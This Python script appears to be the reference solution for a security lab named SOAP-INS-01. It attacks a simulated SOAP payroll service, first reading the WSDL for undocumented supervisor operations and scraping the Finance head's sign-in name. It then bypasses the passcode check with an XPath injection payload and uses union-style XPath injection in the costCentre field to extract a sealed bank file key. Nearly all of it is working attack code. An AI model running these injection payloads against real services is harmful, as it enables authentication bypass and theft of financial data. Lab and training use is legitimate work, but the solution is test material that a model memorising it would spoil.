#!/usr/bin/env python3
"""SOAP-INS-01 reference solution: payroll supervisor session to the bank file key.

1. SOAP (the way in): the PayrollGateway WSDL declares two operations no page describes: OpenSupervisorSession
   (a supervisor's sign-in name and token passcode, returning a ticket) and ExportPayRun (a pay run's lines, with the
   ticket in the SupervisorSession header). Pay runs are supervised by the head of the Finance department.
2. Page: /organization?unit=FIN names the head of Finance; the profile gives the e-mail address, whose local part
   is the portal sign-in name.
3. SOAP, authentication bypass: the sign-in name is looked up exactly, but the passcode is placed in the check as
   text. x' or '1'='1 makes the check true, and the service opens the supervisor's session.
4. SOAP, data extraction: ExportPayRun's costCentre is placed in the predicate as text and every selected element
   is exported as stored. A union with the document's last section (the bank files) returns the sealed December
   bank file with its key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

LAB = "SOAP-INS-01"
USERNAME = "jordan.reyes"
SERVICE = "/soap/PayrollGateway"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
WSDL = "http://schemas.xmlsoap.org/wsdl/"
WSDL_SOAP12 = "http://schemas.xmlsoap.org/wsdl/soap12/"
XSD = "http://www.w3.org/2001/XMLSchema"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


def xml_text(value):
    return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def parse_xml(text, status=200):
    """Parse an answer from the range; documents with a DTD are refused (no entity expansion)."""
    if "<!DOCTYPE" in text or "<!ENTITY" in text:
        finish(False, reason="the answer carries a DTD; refusing to parse it")
    try:
        return ET.fromstring(text)
    except ET.ParseError:
        finish(False, reason=f"the service did not answer with XML (HTTP {status})")


def local(element):
    return element.tag.rsplit("}", 1)[-1]


def first(root, name):
    node = next((n for n in root.iter() if local(n) == name), None)
    return "" if node is None else (node.text or "")


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def call(self, method, path, body=None, headers=None):
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        self.requests += 1
        try:
            with self.opener.open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def soap(self, action, body, header=""):
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP12}">'
                    + (f"<soap:Header>{header}</soap:Header>" if header else "")
                    + f"<soap:Body>{body}</soap:Body></soap:Envelope>")
        status, text = self.call("POST", SERVICE, envelope, {
            "Content-Type": f'application/soap+xml; charset=utf-8; action="{action}"',
            "Authorization": f"Bearer {self.token}"})
        return status, parse_xml(text, status)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)

    status, text = web.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{xml_text(args.password)}"
                            "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 1, SOAP: the WSDL declares the supervisor operations and the session header.
    status, text = web.call("GET", SERVICE + "?wsdl")
    if status != 200:
        finish(False, reason=f"no service description (HTTP {status})")
    wsdl = parse_xml(text)
    tns = wsdl.get("targetNamespace")
    actions = {o.get("soapAction").split("#")[-1]: o.get("soapAction") for o in wsdl.iter(f"{{{WSDL_SOAP12}}}operation")}
    if not {"OpenSupervisorSession", "ExportPayRun"} <= set(actions):
        finish(False, reason=f"the WSDL has no supervisor operations: {sorted(actions)}")
    export_op = next(o for b in wsdl.iter(f"{{{WSDL}}}binding") for o in b.findall(f"{{{WSDL}}}operation")
                     if o.get("name") == "ExportPayRun")
    message = export_op.find(f"{{{WSDL}}}input/{{{WSDL_SOAP12}}}header").get("message").split(":")[-1]
    session_element = next(p.get("element").split(":")[-1] for m in wsdl.iter(f"{{{WSDL}}}message")
                           if m.get("name") == message for p in m.findall(f"{{{WSDL}}}part"))
    ticket_field = next(e.get("name") for d in wsdl.iter(f"{{{XSD}}}element") if d.get("name") == session_element
                        for e in d.iter(f"{{{XSD}}}element") if e is not d)
    who = next(" ".join(d.text.split()) for e in wsdl.iter(f"{{{XSD}}}element") if e.get("name") == "supervisor"
               for d in e.iter(f"{{{XSD}}}documentation"))
    log(f"OpenSupervisorSession and ExportPayRun; header {session_element}/{ticket_field}; supervisor: {who}")

    # Step 2, page: the head of Finance and their sign-in name.
    status, html = web.call("GET", "/login")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"csrf_token": csrf.group(1), "username": USERNAME, "password": args.password})
    web.call("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
    status, html = web.call("GET", "/organization?unit=FIN")
    head = re.search(r'Head of unit</span><span class="kpi-text"><a href="/employees/(E[0-9]{4})">([^<]+)</a>', html)
    if status != 200 or not head:
        finish(False, reason=f"the Finance unit page does not name its head (HTTP {status})")
    status, html = web.call("GET", f"/employees/{head.group(1)}")
    email = re.search(r'href="mailto:([^"@]+)@', html)
    if status != 200 or not email:
        finish(False, reason=f"no e-mail address on {head.group(1)}'s profile (HTTP {status})")
    supervisor = email.group(1)
    log(f"head of Finance: {head.group(2)} ({head.group(1)}), sign-in name {supervisor}")

    # Step 3, SOAP, authentication bypass in the passcode.
    def open_session(passcode):
        body = (f'<pg:OpenSupervisorSession xmlns:pg="{tns}"><pg:supervisor>{xml_text(supervisor)}</pg:supervisor>'
                f"<pg:passcode>{xml_text(passcode)}</pg:passcode></pg:OpenSupervisorSession>")
        status, root = web.soap(actions["OpenSupervisorSession"], body)
        return status, root, " ".join(t.strip() for t in root.itertext() if t.strip())

    status, _, text = open_session("000000")
    log(f"passcode 000000: HTTP {status} {text[-40:]}")
    status, root, text = open_session("x' or '1'='1")
    ticket = first(root, "ticket")
    if status != 200 or not ticket:
        finish(False, reason=f"the passcode check was not bypassed (HTTP {status}: {text[-60:]})")
    log(f"session opened for {first(root, 'supervisor')}: {ticket}")

    # Step 4, SOAP, data extraction in ExportPayRun's costCentre.
    def export(period, cost_centre=None):
        cc = f"<pg:costCentre>{xml_text(cost_centre)}</pg:costCentre>" if cost_centre is not None else ""
        body = f'<pg:ExportPayRun xmlns:pg="{tns}"><pg:period>{period}</pg:period>{cc}</pg:ExportPayRun>'
        header = f'<pg:{session_element} xmlns:pg="{tns}"><pg:{ticket_field}>{ticket}</pg:{ticket_field}></pg:{session_element}>'
        return web.soap(actions["ExportPayRun"], body, header)

    sealed = None
    for year, month in [(2027, 1)] + [(2026, m) for m in range(12, 0, -1)]:
        period = f"{year}-{month:02d}"
        status, root = export(period)
        if status == 200:
            bank = next(n for n in root.iter() if local(n) == "bankFile")
            log(f"{period}: run {first(root, 'status')}, {first(root, 'count')} lines, bank file "
                f"{first(bank, 'reference')} {first(bank, 'status')}")
            if first(bank, "status") == "sealed":
                sealed = (period, first(bank, "reference"))
                break
    if not sealed:
        finish(False, reason="no pay run with a sealed bank file")
    period, reference = sealed

    def records(cost_centre):
        status, root = export(period, cost_centre)
        if status != 200:
            finish(False, reason=f"the export refused the cost centre (HTTP {status}: "
                                 f"{' '.join(t.strip() for t in root.itertext() if t.strip())[-80:]})")
        holder = next(n for n in root.iter() if local(n) == "lines")
        return [(local(n), dict(n.attrib)) for n in holder]

    sections = records("x']|/*/*[last()]|/a[@b='")
    if not sections:
        finish(False, reason="the union adds nothing to the export")
    log(f"/*/*[last()]: {sections}")
    found = records("x']|/*/*[last()]/*|/a[@b='")
    log(f"/*/*[last()]/*: {len(found)} records")
    for name, attrs in found:
        if reference in attrs.values():
            key = next((v for a, v in attrs.items() if "key" in a.lower() and v), None)
            if key:
                finish(True, bank_file_key=key, bank_file=reference, period=period, supervisor=supervisor,
                       requests=web.requests)
    finish(False, reason=f"no key next to {reference}")


if __name__ == "__main__":
    main()
